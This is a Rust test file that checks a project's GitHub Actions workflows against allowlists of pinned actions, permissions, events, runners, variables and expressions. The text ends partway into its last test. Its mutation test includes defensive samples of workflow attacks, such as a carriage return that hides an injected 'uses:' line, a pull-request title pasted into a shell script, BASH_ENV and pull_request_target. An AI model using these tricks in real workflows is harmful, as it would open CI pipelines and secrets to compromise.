//! The workflows of GitHub Actions run only actions that are named by their content, and each job has
//! only the rights that are written down here.
//!
//! The project has no YAML reader, so this test has a small one of its own. It reads only the way in
//! which our files are written, and **whatever it doesn't know is an error**: another character, another
//! way to write a line, another key, action, event, machine, variable or expression. So a new
//! thing in a workflow needs a line here too, and somebody has to think about it. In short:
//!
//! - **Every `uses:` names an action of [`ACTIONS`] by the commit hash that stands there,** with its version as
//!   a comment. A tag like `v7` can be moved to other code, and a commit hash can't.
//! - **Every workflow starts without rights,** and every job names its own, each with a reason. A
//!   right that is more than reading the repository stands in [`MORE`] too.
//! - **Every checkout leaves no token behind** in the folder where the tests run.
//! - **Every job of `release.yml` is held word for word** in `workflows/held-jobs.txt`, and no other job may
//!   stand in that file. They make, sign and offer the files of a release.
//! - **Only `fuzz.yml` starts by the clock or by hand,** and only it has the actions that keep inputs from one
//!   night to the next. No other workflow may name `fuzz`.
//!
//! **What it can't see:**
//!
//! - **What a command in `run:` does.** It can download something and start it, in a container too, or use a
//!   text that a stranger wrote, such as `$GITHUB_HEAD_REF`. In `release.yml` every change of a command is an error.
//!   In the other workflows the small rights limit the harm.
//! - Whether a hash in [`ACTIONS`] belongs to its version. `docs/security/workflows.md` says how to check that.
//! - What a script of the repository does, and what an action does.
//! - Whether GitHub reads a file as this test does. So the test takes few forms, and only plain ones.

use std::iter::Peekable;
use std::path::{Path, PathBuf};
use std::vec::IntoIter;

/// The rights beyond `contents: read`: the workflow, the job and the right.
const MORE: [(&str, &str, &str); 5] = [
    ("release.yml", "unreleased", "contents: write"),
    ("release.yml", "attest", "id-token: write"),
    ("release.yml", "attest", "attestations: write"),
    ("release.yml", "draft", "contents: write"),
    ("release.yml", "draft", "attestations: read"),
];

/// The jobs of `release.yml`. They have to be exactly as `workflows/held-jobs.txt` says, in this order.
const HELD: [&str; 7] = [
    "check",
    "unreleased",
    "zip",
    "ubuntu-22-04",
    "together",
    "attest",
    "draft",
];
const HELD_TEXT: &str = include_str!("workflows/held-jobs.txt");

/// What starts a release. Any other trigger could start one without a tag.
const RELEASE_PUSH: [&str; 2] = ["  push:", "    tags: ['v*']"];

/// One group for everything would let a pull request cancel the run of a tag.
const RELEASE_GROUP: [&str; 3] = [
    "concurrency:",
    "  group: ${{ github.workflow }}-${{ github.event.pull_request.number || github.run_id }}",
    "  cancel-in-progress: ${{ github.event_name == 'pull_request' }}",
];

/// The workflow that fuzzes the parser each night, with the only way in which it starts.
const FUZZ: &str = "fuzz.yml";
const FUZZ_ON: [&str; 4] = [
    "on:",
    "  schedule:",
    "    - cron: 17 2 * * *",
    "  workflow_dispatch:",
];

/// Stands under every list of errors, for somebody who changes a workflow.
const HELP: &str = "The lists are in `crates/efe_cli/tests/workflows.rs`. Write values without quotes, \
    lists of machines as `[a, b]`, longer commands under `run: |`, comments on a line of their own, and \
    `if:` without `${{ }}`.";

/// An action with the one version and commit that every workflow uses, and with what may stand under
/// its `with:`.
struct Action {
    name: &'static str,
    version: &'static str,
    commit: &'static str,
    with: &'static [&'static str],
    /// The one workflow that may use it, if not all may.
    only: Option<&'static str>,
}

static ACTIONS: [Action; 6] = [
    Action {
        name: "actions/checkout",
        version: "v7.0.1",
        commit: "3d3c42e5aac5ba805825da76410c181273ba90b1",
        with: &["fetch-depth", "persist-credentials"],
        only: None,
    },
    Action {
        name: "actions/upload-artifact",
        version: "v7.0.2",
        commit: "cf430e030ddbb5b0abf93d22962f4752f3646cd9",
        with: &["name", "path", "if-no-files-found", "retention-days"],
        only: None,
    },
    Action {
        name: "actions/download-artifact",
        version: "v8.0.2",
        commit: "9000827ccba6bdab643e8b6fd33ac0654aef8333",
        with: &["name", "pattern", "path", "merge-multiple"],
        only: None,
    },
    Action {
        name: "actions/attest",
        version: "v4.2.2",
        commit: "1e69f48acb82d1966a394da916b4c1698aa569d6",
        with: &["subject-path"],
        only: None,
    },
    // What one run keeps in the cache, a later one reads. A release must never read from there.
    Action {
        name: "actions/cache/restore",
        version: "v6.1.0",
        commit: "55cc8345863c7cc4c66a329aec7e433d2d1c52a9",
        with: &["path", "key", "restore-keys"],
        only: Some(FUZZ),
    },
    Action {
        name: "actions/cache/save",
        version: "v6.1.0",
        commit: "55cc8345863c7cc4c66a329aec7e433d2d1c52a9",
        with: &["path", "key"],
        only: Some(FUZZ),
    },
];

/// The events that start a workflow. Others, like `pull_request_target`, can give something that a
/// stranger wrote the rights of this repository. `fuzz.yml` has [`FUZZ_ON`] instead.
const EVENTS: [(&str, &[&str]); 2] = [
    ("push", &["branches", "tags"]),
    ("pull_request", &["paths"]),
];

/// GitHub's own machines. A machine of somebody else would keep what a run leaves on it.
const MACHINES: [&str; 8] = [
    "ubuntu-latest",
    "ubuntu-22.04",
    "ubuntu-26.04",
    "windows-latest",
    "windows-2025",
    "macos-latest",
    "macos-26",
    "macos-26-intel",
];

/// The variables. Some others, like `BASH_ENV`, would run code in every step.
const VARIABLES: [&str; 12] = [
    "CARGO_PROFILE_RELEASE_OVERFLOW_CHECKS",
    "CARGO_TERM_COLOR",
    "EFE_LLVM_MC",
    "GH_REPO",
    "GH_TOKEN",
    "INSIDE",
    "NAME",
    "RUSTDOCFLAGS",
    "RUSTFLAGS",
    "RUST_VERSION",
    "TAG",
    "TARGET",
];

/// With `EFE_BLESS` the tests rewrite their expected files and don't compare them. So only this step of
/// this workflow may have it.
const BLESS: (&str, &str) = ("quick.yml", "What the expected files would be now");

/// What may stand in `${{ … }}` outside `run:`, besides `matrix.…`. Inside `run:` only `matrix.…` may:
/// GitHub puts the value into the script before the shell reads it, so a title of a pull request
/// would run as a command there. The jobs of [`HELD`] may use `github.token` too, and `fuzz.yml` may use
/// `github.run_id`.
const EXPRESSIONS: [&str; 11] = [
    "!cancelled()",
    "!cancelled() && matrix.part == 2",
    "failure()",
    "github.event.pull_request.number || (github.ref == 'refs/heads/main' && github.run_id) || github.ref",
    "github.event.pull_request.number || github.run_id",
    "github.event_name == 'pull_request'",
    "github.ref != 'refs/heads/main'",
    "github.ref",
    "github.ref_name",
    "github.repository",
    "github.workflow",
];

fn github() -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR")).join("../../.github")
}

/// Every file in `dir` and below.
fn files_below(dir: &Path, out: &mut Vec<PathBuf>) {
    for entry in std::fs::read_dir(dir).unwrap_or_else(|e| panic!("{}: {e}", dir.display())) {
        let path = entry.expect("a folder entry").path();
        if path.is_dir() {
            files_below(&path, out);
        } else {
            out.push(path);
        }
    }
    out.sort();
}

// ---- The reader ----

/// A key with what belongs to it, or an item of a list, whose key is `-`.
#[derive(Debug, Default)]
struct Node {
    line: usize,
    column: usize,
    key: String,
    /// What stands behind the key in its line, without the comment.
    value: String,
    comment: String,
    /// The lines under a `|`, as they are.
    text: Vec<String>,
    under: Vec<Node>,
}

impl Node {
    fn get(&self, key: &str) -> Option<&Node> {
        self.under.iter().find(|n| n.key == key)
    }

    /// The value of `key`, or an empty text.
    fn value(&self, key: &str) -> &str {
        self.get(key).map_or("", |n| n.value.as_str())
    }

    /// What stands under `key`, or nothing.
    fn under(&self, key: &str) -> &[Node] {
        self.get(key).map_or(&[], |n| n.under.as_slice())
    }
}

/// YAML ends a line also at a lone `\r`, so a comment could hide a line behind one. Plain ASCII has
/// no other character like that, and none that looks like another one.
fn character_problems(text: &str) -> Vec<String> {
    let mut out = Vec::new();
    for (i, line) in text.split('\n').enumerate() {
        // Git may give Windows other line ends.
        let line = line.strip_suffix('\r').unwrap_or(line);
        if let Some(c) = line.chars().find(|c| !(' '..='~').contains(c)) {
            out.push(format!("line {}: {c:?} isn't plain ASCII text", i + 1));
        }
        // Behind a `\` it would change a command, and nobody would see it.
        if line.ends_with(' ') {
            out.push(format!("line {}: a space at the end", i + 1));
        }
    }
    out
}

fn spaces(line: &str) -> usize {
    line.len() - line.trim_start_matches(' ').len()
}

fn is_key(text: &str) -> bool {
    text.starts_with(|c: char| c.is_ascii_alphabetic())
        && text
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_')
}

/// A name, a number, a path or a pattern of paths.
fn is_word(text: &str) -> bool {
    text.starts_with(|c: char| c.is_ascii_alphanumeric() || c == '.')
        && text
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || "._-/*".contains(c))
}

/// The items of `[a, 'b']`.
fn list(value: &str) -> Option<Vec<&str>> {
    let inner = value.strip_prefix('[')?.strip_suffix(']')?;
    inner
        .split(',')
        .map(|part| {
            let part = part.trim();
            let word = part
                .strip_prefix('\'')
                .and_then(|p| p.strip_suffix('\''))
                .unwrap_or(part);
            is_word(word).then_some(word)
        })
        .collect()
}

/// Nothing, `{}`, a list in one line, or plain text without quotes around it.
fn is_value(value: &str) -> bool {
    if value.is_empty() || value == "{}" {
        return true;
    }
    if value.starts_with('[') {
        return list(value).is_some();
    }
    let starts = value.starts_with(|c: char| c.is_ascii_alphanumeric() || "./$(".contains(c))
        || (value.starts_with('-') && !value.starts_with("- ") && value.len() > 1);
    starts && !value.contains(": ") && !value.ends_with(':')
}

/// The lines that say something, still without what belongs under them.
fn scan(text: &str, wrong: &mut Vec<String>) -> Vec<Node> {
    let lines: Vec<&str> = text.lines().collect();
    let mut out: Vec<Node> = Vec::new();
    let mut next = 0;
    while next < lines.len() {
        let line = lines[next];
        next += 1;
        let number = next;
        let mut column = spaces(line);
        let mut rest = &line[column..];
        if rest.is_empty() || rest.starts_with('#') {
            continue;
        }
        let item = rest.starts_with("- ");
        if item {
            out.push(Node {
                line: number,
                column,
                key: "-".to_owned(),
                ..Node::default()
            });
            column += 2;
            rest = &rest[2..];
        }
        let (said, comment) = rest.split_once(" #").unwrap_or((rest, ""));
        let said = said.trim_end();
        let unclear = rest.contains(" #") && said.contains(['\'', '"']);
        let pair = said.split_once(':').filter(|(key, value)| {
            is_key(key)
                && (value.is_empty() || value.starts_with(' '))
                && (value.trim_start() == "|" || is_value(value.trim_start()))
        });
        let Some((key, value)) = pair.filter(|_| !unclear) else {
            if item && !unclear && is_word(said) {
                if let Some(last) = out.last_mut() {
                    last.value = said.to_owned();
                }
            } else {
                wrong.push(format!(
                    "line {number}: this isn't written in our way: `{}`",
                    line.trim()
                ));
            }
            continue;
        };
        let mut node = Node {
            line: number,
            column,
            key: key.to_owned(),
            value: value.trim_start().to_owned(),
            comment: comment.trim().to_owned(),
            ..Node::default()
        };
        if node.value == "|" {
            while next < lines.len() && (lines[next].is_empty() || spaces(lines[next]) > column) {
                node.text.push(lines[next].to_owned());
                next += 1;
            }
            while node.text.last().is_some_and(String::is_empty) {
                node.text.pop();
            }
        }
        out.push(node);
    }
    out
}

/// Takes the lines that start at `column`, each with what belongs under it: two columns further.
fn tree(lines: &mut Peekable<IntoIter<Node>>, column: usize, wrong: &mut Vec<String>) -> Vec<Node> {
    let mut out: Vec<Node> = Vec::new();
    while let Some(mut node) = lines.next_if(|n| n.column >= column) {
        let line = node.line;
        if node.column > column {
            wrong.push(format!("line {line}: nothing is expected this far right"));
            continue;
        }
        if node.key != "-" && out.iter().any(|n| n.key == node.key) {
            wrong.push(format!("line {line}: `{}` stands there twice", node.key));
        }
        if out
            .first()
            .is_some_and(|n| (n.key == "-") != (node.key == "-"))
        {
            wrong.push(format!("line {line}: a list and keys are mixed"));
        }
        if node.value.is_empty() {
            node.under = tree(lines, column + 2, wrong);
        }
        out.push(node);
    }
    out
}

/// A node in one way of writing, without comments and without the commits of the actions.
fn show(node: &Node, out: &mut Vec<String>) {
    let pad = " ".repeat(node.column);
    if node.key == "-" {
        let first = out.len();
        for child in &node.under {
            show(child, out);
        }
        if node.under.is_empty() {
            out.push(format!("{pad}- {}", node.value));
        } else {
            out[first].replace_range(node.column..=node.column, "-");
        }
        return;
    }
    let value = match node.key.as_str() {
        "uses" => node.value.split('@').next().unwrap_or(""),
        _ => node.value.as_str(),
    };
    out.push(format!("{pad}{}: {value}", node.key).trim_end().to_owned());
    out.extend(node.text.iter().cloned());
    for child in &node.under {
        show(child, out);
    }
}

// ---- The rules ----

/// A key with nothing behind it and nothing under it.
fn empty_problems(node: &Node, wrong: &mut Vec<String>) {
    if node.value.is_empty() && node.under.is_empty() {
        wrong.push(format!("line {}: `{}` says nothing", node.line, node.key));
    }
    for child in &node.under {
        empty_problems(child, wrong);
    }
}

/// Every key of `nodes` has to be one of `known`.
fn only(place: &str, nodes: &[Node], known: &[&str], wrong: &mut Vec<String>) {
    for node in nodes.iter().filter(|n| !known.contains(&n.key.as_str())) {
        wrong.push(format!(
            "line {}: {place} has `{}`, which isn't on our list",
            node.line, node.key
        ));
    }
}

/// What is wrong with the action that `value` names, with the comment behind it.
fn action_problem(file: &str, value: &str, comment: &str) -> Option<&'static str> {
    let Some((name, commit)) = value.split_once('@') else {
        return Some("no commit is named");
    };
    let Some(action) = ACTIONS.iter().find(|a| a.name == name) else {
        return Some("this isn't an action of our list");
    };
    if action.only.is_some_and(|only| only != file) {
        return Some("this workflow may not use this action");
    }
    let digit = |c: char| c.is_ascii_digit() || ('a'..='f').contains(&c);
    if commit.len() != 40 || !commit.chars().all(digit) {
        return Some("this isn't a full commit hash, which has 40 digits");
    }
    let numbers: Vec<&str> = comment.strip_prefix('v').unwrap_or("").split('.').collect();
    let number = |n: &&str| !n.is_empty() && n.chars().all(|c| c.is_ascii_digit());
    if numbers.len() != 3 || !numbers.iter().all(number) {
        return Some("this isn't a whole version, as in `# v1.2.3`");
    }
    if commit != action.commit || comment != action.version {
        return Some("`ACTIONS` has another commit or version for this action");
    }
    None
}

fn step_problems(file: &str, job: &str, step: &Node, wrong: &mut Vec<String>) {
    let line = step.line;
    let place = format!("a step of {job}");
    let known = ["name", "id", "if", "uses", "with", "env", "run"];
    only(&place, &step.under, &known, wrong);
    let blesses = (file, step.value("name")) == BLESS;
    for variable in step.under("env") {
        if !(blesses && variable.key == "EFE_BLESS") {
            only(&place, std::slice::from_ref(variable), &VARIABLES, wrong);
        }
    }
    let Some(action) = step.get("uses") else {
        if step.get("run").is_none() {
            wrong.push(format!("line {line}: {place} has neither `uses` nor `run`"));
        }
        return;
    };
    if step.get("run").is_some() {
        wrong.push(format!("line {line}: {place} has both `uses` and `run`"));
    }
    if let Some(why) = action_problem(file, &action.value, &action.comment) {
        wrong.push(format!("line {}: {why}: `{}`", action.line, action.value));
    }
    let name = action.value.split('@').next().unwrap_or("");
    if let Some(action) = ACTIONS.iter().find(|a| a.name == name) {
        only(name, step.under("with"), action.with, wrong);
    }
    let with = step.get("with");
    if name == "actions/checkout" && with.map_or("", |w| w.value("persist-credentials")) != "false"
    {
        wrong.push(format!(
            "line {line}: this checkout would leave its token behind, without `persist-credentials: false`"
        ));
    }
}

/// Every value of `os:` in a matrix.
fn systems<'a>(node: &'a Node, out: &mut Vec<&'a str>) {
    if node.key == "os" {
        out.extend(list(&node.value).unwrap_or_else(|| vec![node.value.as_str()]));
    }
    for child in &node.under {
        systems(child, out);
    }
}

/// The rights that a job names.
fn rights(job: &Node) -> Vec<String> {
    job.under("permissions")
        .iter()
        .map(|r| format!("{}: {}", r.key, r.value))
        .collect()
}

fn job_problems(file: &str, job: &Node, wrong: &mut Vec<String>) {
    let name = job.key.as_str();
    let place = format!("the job {name}");
    let known = [
        "name",
        "needs",
        "if",
        "strategy",
        "runs-on",
        "permissions",
        "timeout-minutes",
        "env",
        "steps",
    ];
    only(&place, &job.under, &known, wrong);
    only(&place, job.under("env"), &VARIABLES, wrong);

    let named = rights(job);
    if named.is_empty() {
        wrong.push(format!(
            "{name}: the job has to name its rights, with a line for each"
        ));
    }
    for (right, node) in named.iter().zip(job.under("permissions")) {
        if node.comment.is_empty() {
            wrong.push(format!("{name}: `{right}` has no reason"));
        }
        if right != "contents: read" && !MORE.contains(&(file, name, right.as_str())) {
            wrong.push(format!("{name}: `{right}` is more than the test allows"));
        }
    }

    let strategy = job.under("strategy");
    only(&place, strategy, &["fail-fast", "matrix"], wrong);
    let mut machines = Vec::new();
    for matrix in strategy.iter().filter(|n| n.key == "matrix") {
        let known = [
            "os",
            "part",
            "name",
            "target",
            "rustflags",
            "program",
            "inside",
        ];
        for node in &matrix.under {
            if node.key == "include" {
                for item in &node.under {
                    only("the matrix", &item.under, &known, wrong);
                }
            } else {
                only("the matrix", std::slice::from_ref(node), &known, wrong);
            }
        }
        systems(matrix, &mut machines);
        let mut shown = Vec::new();
        show(matrix, &mut shown);
        // A command may use `matrix.…`, so nothing from outside may get into it.
        if let Some(line) = shown.iter().find(|l| l.contains("${{")) {
            wrong.push(format!(
                "{name}: an expression in the matrix: `{}`",
                line.trim()
            ));
        }
    }
    let machine = job.value("runs-on");
    if machine != "${{ matrix.os }}" {
        machines.push(machine);
    }
    if machines.is_empty() || machines.contains(&"") {
        wrong.push(format!(
            "{name}: the machine has to stand in the line of `runs-on:` or `os:`"
        ));
        machines.retain(|m| !m.is_empty());
    }
    for machine in machines.iter().filter(|m| !MACHINES.contains(m)) {
        wrong.push(format!(
            "{name}: `{machine}` isn't a machine of GitHub's that we use"
        ));
    }

    if job.under("steps").is_empty() {
        wrong.push(format!("{name}: there are no steps"));
    }
    for step in job.under("steps") {
        step_problems(file, name, step, wrong);
    }
}

/// Looks at each `${{ … }}` in `node` and under it. `also` is what may stand there beside [`EXPRESSIONS`].
fn expression_problems(node: &Node, also: &[&str], wrong: &mut Vec<String>) {
    let said = format!("{}\n{}", node.value, node.text.join("\n"));
    let mut rest = said.as_str();
    while let Some(at) = rest.find("${{") {
        rest = &rest[at + 3..];
        let end = rest.find("}}").unwrap_or(rest.len());
        let inner = rest[..end].trim();
        let matrix = inner.strip_prefix("matrix.").is_some_and(is_key);
        let listed = node.key != "run" && (EXPRESSIONS.contains(&inner) || also.contains(&inner));
        if !matrix && !listed {
            wrong.push(format!(
                "line {}: the expression `{inner}` isn't on our list for this place",
                node.line
            ));
        }
        rest = &rest[end..];
    }
    for child in &node.under {
        expression_problems(child, also, wrong);
    }
}

/// The first line in which the jobs of [`HELD`] aren't what `held-jobs.txt` says.
fn held_problem(top: &Node) -> Option<String> {
    let mut have: Vec<String> = Vec::new();
    for name in HELD {
        if let Some(job) = top.get("jobs").and_then(|jobs| jobs.get(name)) {
            show(job, &mut have);
        }
    }
    if let Some(job) = top
        .under("jobs")
        .iter()
        .find(|j| !HELD.contains(&j.key.as_str()))
    {
        return Some(format!(
            "the job `{}` isn't in tests/workflows/held-jobs.txt",
            job.key
        ));
    }
    let want: Vec<&str> = HELD_TEXT.lines().collect();
    if have == want {
        return None;
    }
    let same = have.iter().zip(&want).take_while(|(h, w)| h == *w).count();
    Some(format!(
        "a held job isn't what tests/workflows/held-jobs.txt says. Line {} there is `{}`, and here it is `{}`",
        same + 1,
        want.get(same).copied().unwrap_or(""),
        have.get(same).map_or("", String::as_str)
    ))
}

/// The packages in `fuzz/` are not ours, and what a run of it keeps comes from outside too.
const ONLY_FUZZ: &str = "only `fuzz.yml` may name `fuzz`";

fn names_fuzz(text: &str) -> bool {
    text.to_lowercase().contains("fuzz")
}

/// Everything that is wrong with one workflow.
fn workflow_problems(file: &str, text: &str) -> Vec<String> {
    let mut wrong = character_problems(text);
    let lines = scan(text, &mut wrong);
    let under = tree(&mut lines.into_iter().peekable(), 0, &mut wrong);
    if !wrong.is_empty() {
        // Whatever follows from a file that can't be read would only confuse.
        return wrong;
    }
    let top = Node {
        under,
        ..Node::default()
    };
    let known = [
        "name",
        "on",
        "permissions",
        "concurrency",
        "env",
        "defaults",
        "jobs",
    ];
    only("the file", &top.under, &known, &mut wrong);
    only("the file", top.under("env"), &VARIABLES, &mut wrong);
    let known = ["group", "cancel-in-progress"];
    only("the file", top.under("concurrency"), &known, &mut wrong);

    if top.under("on").is_empty() {
        wrong.push("`on:` needs a line for each event".to_owned());
    }
    let mut shown = Vec::new();
    if let Some(on) = top.get("on") {
        show(on, &mut shown);
    }
    if file == FUZZ && shown != FUZZ_ON {
        wrong.push("`on:` of the fuzzing isn't what `FUZZ_ON` says".to_owned());
    }
    for event in top.under("on").iter().filter(|_| file != FUZZ) {
        match EVENTS.iter().find(|e| e.0 == event.key) {
            Some((name, known)) => only(name, &event.under, known, &mut wrong),
            None => wrong.push(format!(
                "it starts on `{}`, which isn't on our list of events",
                event.key
            )),
        }
        if event.key == "push" && event.under.is_empty() {
            wrong.push("it starts on every `push`: name the branches or tags".to_owned());
        }
        for child in &event.under {
            empty_problems(child, &mut wrong);
        }
    }
    for node in top.under.iter().filter(|n| n.key != "on") {
        empty_problems(node, &mut wrong);
    }
    if top.value("permissions") != "{}" {
        wrong.push("the file has to start without rights: `permissions: {}`".to_owned());
    }
    if let Some(defaults) = top.get("defaults") {
        let mut shown = Vec::new();
        show(defaults, &mut shown);
        if shown != ["defaults:", "  run:", "    shell: bash"] {
            wrong.push("`defaults:` may only say that the shell is bash".to_owned());
        }
    }

    if file != FUZZ && names_fuzz(text) {
        wrong.push(ONLY_FUZZ.to_owned());
    }

    let jobs = top.under("jobs");
    if jobs.is_empty() {
        wrong.push("no job was found".to_owned());
    }
    for job in jobs {
        job_problems(file, job, &mut wrong);
        let also: &[&str] = match file {
            "release.yml" if HELD.contains(&job.key.as_str()) => &["github.token"],
            FUZZ => &["github.run_id"],
            _ => &[],
        };
        expression_problems(job, also, &mut wrong);
    }
    for node in top.under.iter().filter(|n| n.key != "jobs") {
        expression_problems(node, &[], &mut wrong);
    }

    // A right that nothing uses any more has to go from the list too.
    for (_, name, right) in MORE.iter().filter(|m| m.0 == file) {
        let job = jobs.iter().find(|j| j.key == *name);
        if !job.is_some_and(|j| rights(j).iter().any(|r| r == right)) {
            wrong.push(format!("{name} doesn't have `{right}` any more"));
        }
    }
    if file == "release.yml" {
        wrong.extend(held_problem(&top));
        let mut shown = Vec::new();
        if let Some(push) = top.get("on").and_then(|on| on.get("push")) {
            show(push, &mut shown);
        }
        if shown != RELEASE_PUSH {
            wrong.push("only the tag of a version may start a release".to_owned());
        }
        let mut shown = Vec::new();
        if let Some(group) = top.get("concurrency") {
            show(group, &mut shown);
        }
        if shown != RELEASE_GROUP {
            wrong.push("`concurrency:` of a release isn't what `RELEASE_GROUP` says".to_owned());
        }
    }
    wrong
}

// ---- The tests ----

#[test]
fn every_workflow_has_only_what_is_on_the_lists() {
    let mut files = Vec::new();
    files_below(&github(), &mut files);
    let mut workflows = Vec::new();
    let mut wrong = Vec::new();
    for path in &files {
        let inside = path.strip_prefix(github()).expect("a file in .github");
        let name = inside.to_string_lossy().replace('\\', "/");
        if let Some(file) = name.strip_prefix("workflows/") {
            let text = std::fs::read_to_string(path).expect("a workflow is text");
            let problems = workflow_problems(file, &text);
            wrong.extend(problems.iter().map(|p| format!("{name}: {p}")));
            workflows.push(file.to_owned());
        } else if name.to_lowercase().ends_with("ml") && !name.starts_with("ISSUE_TEMPLATE/") {
            wrong.push(format!(
                "{name}: YAML stands only in `workflows` and `ISSUE_TEMPLATE`"
            ));
        }
    }
    // The scripts that the workflows start.
    files.retain(|path| !path.starts_with(github().join("workflows")));
    files_below(&github().join("../release"), &mut files);
    for path in &files {
        let text = std::fs::read(path).expect("a file");
        if names_fuzz(&String::from_utf8_lossy(&text)) {
            wrong.push(format!("{}: {ONLY_FUZZ}", path.display()));
        }
    }
    assert!(wrong.is_empty(), "{}\n\n{HELP}", wrong.join("\n"));
    for file in ["ci.yml", FUZZ, "release.yml"] {
        assert!(workflows.iter().any(|w| w == file), "{file} wasn't found");
    }
}

/// Makes one change after the other in `good` and returns those that don't give their error.
fn missed(file: &str, good: &str, changes: &[(&str, &str, &str)]) -> Vec<String> {
    let found = workflow_problems(file, good);
    let mut out = Vec::new();
    if !found.is_empty() {
        out.push(format!("without a change: {}", found.join("; ")));
    }
    for &(from, to, error) in changes {
        if !good.contains(from) {
            out.push(format!("{from:?} isn't in the file"));
            continue;
        }
        let found = workflow_problems(file, &good.replacen(from, to, 1));
        if !found.iter().any(|p| p.contains(error)) {
            out.push(format!(
                "{from:?} to {to:?} has to say {error:?}, and says {found:?}"
            ));
        }
    }
    out
}

const SAMPLE: &str = "\
name: x
on:
  push:
    branches: [main]
  pull_request:

permissions: {}

jobs:
  one:
    strategy:
      matrix:
        os: [ubuntu-latest, macos-26]
    runs-on: ${{ matrix.os }}
    permissions:
      contents: read # to check out the repository
    steps:
      # A comment.
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false
      - name: Say something
        env:
          NAME: ${{ github.ref_name }}
        run: |
          # The last line is only text.
          echo \"$NAME\" ${{ matrix.os }}
          persist-credentials: false
";

#[test]
fn each_wrong_line_gives_its_error() {
    let written = "isn't written in our way";
    let ascii = "isn't plain ASCII";
    let start = "has to start without rights";
    let names = "has to name its rights";
    let more = "is more than the test allows";
    let token = "would leave its token behind";
    let listed = "isn't an action of our list";
    let hash = "isn't a full commit hash";
    let version = "isn't a whole version";
    let other = "has another commit or version";
    let machine = "isn't a machine of GitHub's";
    let place = "isn't on our list for this place";
    let job = "    permissions:\n      contents: read # to check out the repository\n";
    let commit = "3d3c42e5aac5ba805825da76410c181273ba90b1";
    let wrong = missed(
        "x.yml",
        SAMPLE,
        &[
            // The rights.
            ("permissions: {}\n", "", start),
            ("permissions: {}", "permissions: write-all", start),
            ("permissions: {}", "permissions:\n  contents: read", start),
            (job, "", names),
            (job, "    permissions: write-all\n", names),
            (job, "    permissions: {}\n", names),
            ("\n    steps:", "\n  two:\n    steps:", names),
            ("contents: read #", "contents: write #", more),
            (
                "repository\n",
                "repository\n      id-token: write # to sign\n",
                more,
            ),
            (" # to check out the repository", "", "has no reason"),
            // The token. The line in the text of `run:` doesn't count.
            (
                "persist-credentials: false",
                "persist-credentials: true",
                token,
            ),
            ("persist-credentials: false", "fetch-depth: 0", token),
            // The events.
            (
                "  push:",
                "  pull_request_target:",
                "starts on `pull_request_target`",
            ),
            (
                "  pull_request:\n",
                "  issue_comment:\n    types: [created]\n",
                "starts on `issue_comment`",
            ),
            (
                "on:\n  push:\n    branches: [main]\n  pull_request:\n",
                "on: [push, workflow_run]\n",
                "a line for each event",
            ),
            (
                "  pull_request:\n",
                "  workflow_dispatch:\n",
                "starts on `workflow_dispatch`",
            ),
            (
                "  push:\n    branches: [main]\n",
                "  push:\n",
                "starts on every `push`",
            ),
            (
                "    branches: [main]\n",
                "    branches:\n",
                "`branches` says nothing",
            ),
            // The actions.
            ("actions/checkout", "some/thing", listed),
            ("actions/checkout", "Actions/checkout", listed),
            ("actions/checkout", "./.github/own", listed),
            ("actions/checkout", "docker://alpine", listed),
            (commit, "v7", hash),
            (commit, "main", hash),
            ("90b1 #", "90b #", hash),
            ("90b1 #", "90bg #", hash),
            ("90b1 #", "90B1 #", hash),
            (" # v7.0.1", "", version),
            (" # v7.0.1", " # v7", version),
            (" # v7.0.1", " # newest", version),
            (" # v7.0.1", " # v7.0.2", other),
            ("90b1 #", "90b2 #", other),
            (
                "@3d3c42e5aac5ba805825da76410c181273ba90b1",
                "",
                "no commit is named",
            ),
            (
                "        with:\n",
                "        with:\n          repository: some/thing\n",
                "has `repository`",
            ),
            // The machines.
            (
                "[ubuntu-latest, macos-26]",
                "[ubuntu-latest, self-hosted]",
                machine,
            ),
            ("${{ matrix.os }}", "self-hosted", machine),
            ("${{ matrix.os }}", "[self-hosted, linux]", machine),
            (
                "os: [ubuntu-latest, macos-26]",
                "os:\n          - ubuntu-latest\n          - macos-26",
                "has to stand in the line of `runs-on:`",
            ),
            (
                "os: [ubuntu-latest, macos-26]",
                "os: [ubuntu-latest]\n        part: ${{ github.ref_name }}",
                "an expression in the matrix",
            ),
            // Keys that we don't use.
            (
                "    steps:",
                "    container: alpine:latest\n    steps:",
                "has `container`",
            ),
            (
                "    steps:",
                "    services:\n      db:\n        image: postgres\n    steps:",
                "has `services`",
            ),
            (
                "    steps:",
                "    uses: some/thing/.github/workflows/x.yml@main\n    steps:",
                "has `uses`",
            ),
            (
                "    steps:",
                "    secrets: inherit\n    steps:",
                "has `secrets`",
            ),
            (
                "        run: |",
                "        shell: python\n        run: |",
                "has `shell`",
            ),
            ("NAME: $", "BASH_ENV: $", "has `BASH_ENV`"),
            ("NAME: $", "EFE_BLESS: $", "has `EFE_BLESS`"),
            // Expressions.
            ("echo", "echo ${{ github.event.pull_request.title }}", place),
            (
                "echo",
                "echo ${{ github['event'].pull_request.title }}",
                place,
            ),
            ("echo", "echo ${{ github.head_ref }}", place),
            ("echo", "echo ${{ github.ref_name }}", place),
            ("github.ref_name", "secrets.KEY", place),
            ("github.ref_name", "github.token", place),
            // Other ways to write YAML.
            (
                "A comment.",
                "A comment.\r      - uses: some/thing@main",
                ascii,
            ),
            (
                "A comment.",
                "A comment.\u{85}      - uses: some/thing@main",
                ascii,
            ),
            ("    steps:", "\tsteps:", ascii),
            ("A comment.", "A comment. ", "a space at the end"),
            ("- uses", "- \"us\\x65s\"", written),
            ("- uses", "- 'uses'", written),
            ("- uses: ", "- ? uses\n        : ", written),
            ("- uses", "- { uses", written),
            ("- uses: ", "- uses : ", written),
            ("with:", "with: &a", written),
            ("with:", "<<: *a", written),
            ("run: |", "run: >", written),
            ("name: x", "name: \"x\"", written),
            (
                "    runs-on:",
                "    runs-on: ubuntu-latest\n    runs-on:",
                "stands there twice",
            ),
            (
                "branches: [main]",
                "branches: [main]\n      tags: [v1]",
                "this far right",
            ),
        ],
    );
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
    let windows = SAMPLE.replace('\n', "\r\n");
    assert_eq!(workflow_problems("x.yml", &windows), Vec::<String>::new());
}

/// The same with the real file, for everything that makes, signs and offers a release.
#[test]
fn each_change_of_a_held_job_is_found() {
    let path = github().join("workflows/release.yml");
    let text = std::fs::read_to_string(path).expect("release.yml");
